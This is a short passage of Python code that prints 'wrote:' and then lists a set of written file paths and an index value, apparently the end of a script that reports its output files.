    print("wrote:")
    for p in paths:
        print("  ", p)
    print("  ", idx)
